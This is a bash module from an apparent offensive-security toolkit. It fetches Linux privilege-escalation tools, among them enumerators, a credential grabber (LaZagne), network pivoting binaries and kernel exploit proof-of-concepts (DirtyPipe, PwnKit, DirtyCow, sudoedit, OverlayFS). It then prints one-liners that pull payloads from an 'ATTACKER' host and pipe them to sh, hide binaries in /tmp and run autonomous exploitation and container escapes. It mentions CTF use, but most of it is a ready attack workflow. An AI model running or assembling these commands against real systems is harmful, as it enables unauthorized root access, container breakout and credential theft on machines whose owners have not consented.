# shellcheck shell=bash
# privesc-linux.sh — stage Linux PrivEsc payloads + delivery helpers.
#
# Flow mirrors privesc-win.sh:
#   1. Fetch the latest release of every Linux privesc staple into payloads/privesc-linux/ (idempotent)
#   2. Print one-liner wget/curl/base64 recipes to pull them from the target
#   3. Explain what to run on target: linpeas → LES → pspy → traitor → exploit-specific
#
# What target-side runs look like (summary):
#   id ; uname -a ; cat /etc/*release* ; sudo -l         # orientation
#   wget -qO- http://LHOST:PORT/linpeas.sh | sh | tee /tmp/l.txt
#   ./pspy64 -pf -i 1000                                 # watch cron / short-lived procs
#   ./linux-exploit-suggester.sh -k $(uname -r)
#   ./traitor -a                                          # autonomous enum+exploit
#   ./cdk run auto-escape                                 # container escapes
#
# Reference lives alongside in notes/gtfobins.txt (dumped once by the sync).

run() {
  local pd="$WR_HOME/payloads/privesc-linux"
  mkdir -p "$pd"

  # Fetch map: path => URL. Idempotent — resumes on partial pulls.
  declare -A DL
  # --- enumerators ---
  DL[linpeas.sh]="https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas.sh"
  DL[linpeas_small.sh]="https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas_small.sh"
  DL[lse.sh]="https://raw.githubusercontent.com/diego-treitos/linux-smart-enumeration/master/lse.sh"
  DL[linux-exploit-suggester.sh]="https://raw.githubusercontent.com/mzet-/linux-exploit-suggester/master/linux-exploit-suggester.sh"
  DL[LinEnum.sh]="https://raw.githubusercontent.com/rebootuser/LinEnum/master/LinEnum.sh"
  DL[linuxprivchecker.py]="https://raw.githubusercontent.com/sleventyeleven/linuxprivchecker/master/linuxprivchecker.py"
  # --- process-watcher (static, no deps) ---
  DL[pspy64]="https://github.com/DominicBreuker/pspy/releases/latest/download/pspy64"
  DL[pspy64s]="https://github.com/DominicBreuker/pspy/releases/latest/download/pspy64s"
  DL[pspy32]="https://github.com/DominicBreuker/pspy/releases/latest/download/pspy32"
  DL[pspy32s]="https://github.com/DominicBreuker/pspy/releases/latest/download/pspy32s"
  # --- autonomous exploitation ---
  DL[traitor-amd64]="https://github.com/liamg/traitor/releases/latest/download/traitor-amd64"
  # --- container escape toolkit ---
  DL[cdk_linux_amd64]="https://github.com/cdk-team/CDK/releases/latest/download/cdk_linux_amd64"
  # --- credential grabbers (post foothold) ---
  DL[lazagne-linux]="https://github.com/AlessandroZ/LaZagne/releases/latest/download/lazagne"
  # --- static networking helpers ---
  DL[socat-x86_64]="https://github.com/andrew-d/static-binaries/raw/master/binaries/linux/x86_64/socat"
  DL[ncat-x86_64]="https://github.com/andrew-d/static-binaries/raw/master/binaries/linux/x86_64/ncat"
  DL[nmap-x86_64]="https://github.com/andrew-d/static-binaries/raw/master/binaries/linux/x86_64/nmap"
  DL[busybox-x86_64]="https://busybox.net/downloads/binaries/1.35.0-x86_64-linux-musl/busybox"
  DL[chisel_linux_amd64.gz]="https://github.com/jpillora/chisel/releases/latest/download/chisel_linux_amd64.gz"
  # --- shell upgrade / stabilizer ---
  DL[stty-stabilizer.sh]="https://raw.githubusercontent.com/InfosecMatter/Minimalistic-offensive-security-tools/master/stty-stabilizer.sh"
  # --- Dirty* era + modern kernel exploit staples (keep around; most CTFs run old kernels) ---
  DL[dirtypipe-poc.c]="https://raw.githubusercontent.com/AlexisAhmed/CVE-2022-0847-DirtyPipe-Exploits/main/exploit-1.c"
  DL[dirtycow-poc.c]="https://raw.githubusercontent.com/FireFart/dirtycow/master/dirty.c"
  DL[pwnkit-poc.c]="https://raw.githubusercontent.com/berdav/CVE-2021-4034/main/cve-2021-4034.c"
  DL[sudoedit-cve-2023-22809.sh]="https://raw.githubusercontent.com/n3m1sys/CVE-2023-22809-sudoedit-POC/main/exploit.sh"
  DL[overlayfs-cve-2023-0386.c]="https://raw.githubusercontent.com/sxlmnwb/CVE-2023-0386/main/exp.c"

  wr_sect "fetching Linux privesc bundle → $pd  (resume-friendly)"
  for name in "${!DL[@]}"; do
    local dst="$pd/$name"
    if [[ -s "$dst" ]]; then
      wr_dim "✓ $name"
      continue
    fi
    if wr_have curl; then
      if curl -sL --max-time 45 -o "$dst.tmp" "${DL[$name]}" && [[ -s "$dst.tmp" ]]; then
        mv "$dst.tmp" "$dst"
        # mark .sh / exec-like files as executable for local test
        case "$name" in
          *.sh|*.py|pspy*|traitor-*|cdk_*|lazagne-*|socat-*|ncat-*|nmap-*|busybox-*) chmod +x "$dst" 2>/dev/null;;
        esac
        wr_ok "fetched $name"
      else
        rm -f "$dst.tmp"
        wr_warn "fetch failed: $name  (${DL[$name]})"
      fi
    fi
  done

  # Pull a cached GTFOBins index for offline reference
  if [[ ! -s "$pd/gtfobins-index.txt" ]] && wr_have curl; then
    curl -sL --max-time 30 https://gtfobins.github.io/ 2>/dev/null \
      | sed -nE 's|.*href="/gtfobins/([^/"]+)/".*|\1|p' | sort -u \
      > "$pd/gtfobins-index.txt" 2>/dev/null || true
    if [[ -s "$pd/gtfobins-index.txt" ]]; then
      wr_ok "cached GTFOBins binary names → $pd/gtfobins-index.txt  ($(wc -l < "$pd/gtfobins-index.txt") entries)"
    fi
  fi

  # --- delivery one-liners ---
  wr_banner "linux delivery one-liners (lhost=${WR_LHOST:-<set --lhost>}:${WR_LPORT})"
  cat <<EON

# ---- serve from this host ----
cd $pd
python3 -m http.server ${WR_LPORT}

# ---- on target: pull & run (prefer piping linpeas straight to sh for shortest footprint) ----
curl -sL http://${WR_LHOST:-ATTACKER}:${WR_LPORT}/linpeas.sh | sh | tee /tmp/l.txt
wget -qO- http://${WR_LHOST:-ATTACKER}:${WR_LPORT}/linpeas.sh | sh | tee /tmp/l.txt

# ---- pspy (pulls short-lived processes + crons) ----
wget -qO /tmp/.p http://${WR_LHOST:-ATTACKER}:${WR_LPORT}/pspy64s && chmod +x /tmp/.p && /tmp/.p -pf -i 1000

# ---- linux-exploit-suggester ----
wget -qO- http://${WR_LHOST:-ATTACKER}:${WR_LPORT}/linux-exploit-suggester.sh | sh

# ---- traitor (autonomous; just run and watch) ----
wget -qO /tmp/.t http://${WR_LHOST:-ATTACKER}:${WR_LPORT}/traitor-amd64 && chmod +x /tmp/.t && /tmp/.t -a

# ---- container escape probe (CDK) ----
wget -qO /tmp/.c http://${WR_LHOST:-ATTACKER}:${WR_LPORT}/cdk_linux_amd64 && chmod +x /tmp/.c && /tmp/.c evaluate && /tmp/.c run auto-escape

# ---- 60-second triage without any tooling ----
id ; uname -a ; cat /etc/*release* 2>/dev/null
sudo -l 2>/dev/null
find / -perm -4000 -type f 2>/dev/null | tee /tmp/suid.txt
find / -writable -type d 2>/dev/null | grep -Ev '^(/proc|/sys|/run|/tmp|/dev)' | head -20
ps auxf
getcap -r / 2>/dev/null
cat /etc/crontab /etc/cron.*/* 2>/dev/null
ls -la /root/ /home/*/ 2>/dev/null
mount | grep -v 'ro,'
# container probe
test -f /.dockerenv && echo "IN DOCKER"
grep -q docker /proc/1/cgroup && echo "IN DOCKER"

# ---- SUID → GTFOBins check (feed each from /tmp/suid.txt) ----
# https://gtfobins.github.io/#+suid    — list is cached in gtfobins-index.txt

# ---- kernel-based exploits (compile on target or static-musl beforehand) ----
# DirtyPipe        kernel 5.8 → 5.16.11, 5.15.25, 5.10.102 (fixed)
gcc dirtypipe-poc.c -o /tmp/dp && /tmp/dp /etc/passwd 1 ootoo:
# DirtyCow         kernel 2.6.22 → 4.8.3 (ancient; still appears in CTFs)
# PwnKit (polkit)  CVE-2021-4034 — any system w/ pkexec setuid root
gcc pwnkit-poc.c -o /tmp/pk && /tmp/pk
# OverlayFS        CVE-2023-0386 — Ubuntu 22.04 LTS unpatched
# sudoedit         CVE-2023-22809 — sudo < 1.9.12p2

EON

  wr_report "privesc-linux" "- bundle in payloads/privesc-linux/; see one-liners in privesc-linux.log"
}
